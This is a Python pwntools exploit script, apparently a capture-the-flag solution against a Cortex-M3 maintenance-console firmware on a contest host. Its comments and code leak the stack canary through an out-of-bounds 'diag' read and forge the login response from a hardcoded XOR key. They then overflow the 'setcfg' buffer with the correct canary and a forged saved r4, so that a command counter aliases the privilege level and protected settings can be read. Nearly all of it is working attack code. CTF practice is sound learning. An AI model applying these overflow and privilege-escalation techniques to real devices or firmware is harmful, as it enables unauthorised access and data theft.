#!/usr/bin/env python3
# PR-2100 "最後の砦" — read protected settings (FLAG) from the live maintenance MCU.
#
# Firmware analysis (fw.bin, Cortex-M3 Thumb, base 0x0):
#   * SVC id=2 reads protected setting store @0x20080000. idx 0x20..0x3f = FLAG
#     (boot copies flash 0x1504 -> store[0x20+]). The SVC handler rejects idx>=0x20
#     unless the unlock level word at *0x20000004 >= 3.
#   * session struct piVar2 = 0x20000004 : [0]=level, [1]=challenge, [2]=cmd counter.
#   * login  : response(8hex,big-endian) must equal KEY ^ challenge, KEY=0x5a6b7c8d
#              (hardcoded const). On success sets level=1  -> unlocks `setcfg`.
#   * setcfg : requires level!=0. Copies our hex into a 32-byte stack buffer with a
#              stack-canary-guarded overflow (FUN_000009ac). Overflow layout from the
#              buffer start: [0:32]=cfg, [32:36]=canary, [40:44]=saved r4,
#              [44:48]=saved r5, [48:52]=saved lr(return). Epilogue: pop {r4,r5,pc}.
#   * diag <n> <hex> : copies 0x40 bytes to a 64-byte stack buffer then echoes n bytes
#              (n up to 0x80) -> OOB read. output byte[64:68] = the stack canary guard.
#   * The console loop (FUN_00000fb4) keeps piVar2 in r4 (loaded once @0xfd6, loop top
#     @0xfd8, never reloaded) and every command does *(r4+8)++ (the counter) @0xfe8.
#
# Exploit (no ROP): leak canary via diag; login -> level=1; setcfg overflow with the
#   correct canary and saved r4 := 0x1ffffffc, returning cleanly to 0x11d8 (loop) with
#   sp intact. Now r4+8 == 0x20000004, so every subsequent command increments the LEVEL.
#   A couple of harmless commands push level >= 3, then `setting <idx>` reads the FLAG.

import sys
from pwn import remote, context, u32, p32

context.log_level = "info"

HOST, PORT = "pwn-03.ctfd.contest", 30004
KEY = 0x5A6B7C8D
RET_SETCFG = 0x11D8 | 1   # thumb bit; setcfg call site returns here -> b 0xfd8 (loop)
FAKE_R4 = 0x1FFFFFFC      # +8 == 0x20000004 (level). counter increments alias level.
PROMPT = b"maint> "


def rl(io):
    return io.recvuntil(PROMPT)


def cmd(io, line, t=4):
    io.sendline(line if isinstance(line, bytes) else line.encode())
    return rl(io)


def leak_canary(io):
    out = cmd(io, "diag 72 00")
    # line like: RX[72]: <hex>
    for ln in out.split(b"\n"):
        ln = ln.strip()
        if ln.startswith(b"RX["):
            hexpart = ln.split(b":", 1)[1].strip()
            data = bytes.fromhex(hexpart.decode())
            canary = u32(data[64:68])
            return canary
    raise RuntimeError("diag leak failed: %r" % out)


def login(io):
    io.sendline(b"login")
    out = io.recvuntil(PROMPT)
    # "challenge: xxxxxxxx"
    chal = None
    for ln in out.split(b"\n"):
        ln = ln.strip()
        if ln.startswith(b"challenge:"):
            chal = int(ln.split(b":", 1)[1].strip(), 16)
    if chal is None:
        raise RuntimeError("no challenge: %r" % out)
    resp = "%08x" % (KEY ^ chal)
    out = cmd(io, "login " + resp)
    if b"granted" not in out:
        raise RuntimeError("login failed (resp=%s): %r" % (resp, out))
    return chal, resp


def build_setcfg_payload(canary):
    buf = b"A" * 32              # [0:32]  config bytes (harmless)
    buf += p32(canary)          # [32:36] stack canary
    buf += b"B" * 4             # [36:40] padding
    buf += p32(FAKE_R4)         # [40:44] saved r4  -> piVar2 aliased
    buf += p32(0xDEADBEEF)      # [44:48] saved r5  (reloaded by caller, don't care)
    buf += p32(RET_SETCFG)      # [48:52] saved lr  -> clean return to loop
    return buf


def read_setting(io, idx):
    out = cmd(io, "setting %02x" % idx)
    for ln in out.split(b"\n"):
        ln = ln.strip()
        if ln.startswith(b"value:"):
            return int(ln.split(b":", 1)[1].strip(), 16)
    return None  # denied / out of range


def main():
    io = remote(HOST, PORT)
    rl(io)  # banner
    canary = leak_canary(io)
    print("[*] leaked canary = 0x%08x" % canary)

    chal, resp = login(io)
    print("[*] challenge=0x%08x response=%s" % (chal, resp))
    print("[*] status after login:", cmd(io, "status").strip())

    payload = build_setcfg_payload(canary)
    print("[*] setcfg payload (%d bytes): %s" % (len(payload), payload.hex()))
    out = cmd(io, "setcfg " + payload.hex())
    if b"cfg updated" not in out:
        print("[!] setcfg reply:", out)

    # Pump the level past 3 with harmless (unknown) commands. Each command does the
    # aliased counter increment *(0x20000004)++. level was 1 after login.
    for _ in range(4):
        cmd(io, "zz")  # unknown command: only touches the counter (= level now)

    # Read the flag bytes idx 0x20.. until a NUL/garbage after the closing brace.
    flag = bytearray()
    for idx in range(0x20, 0x40):
        b = read_setting(io, idx)
        if b is None:
            print("[!] idx 0x%02x denied (level too low?)" % idx)
            # one extra pump then retry once
            cmd(io, "zz")
            b = read_setting(io, idx)
            if b is None:
                break
        if b == 0:
            break
        flag.append(b)
        if b == ord("}"):
            break
    print("[+] FLAG bytes:", bytes(flag))
    try:
        print("[+] FLAG:", bytes(flag).decode())
    except Exception:
        pass
    io.close()


if __name__ == "__main__":
    main()
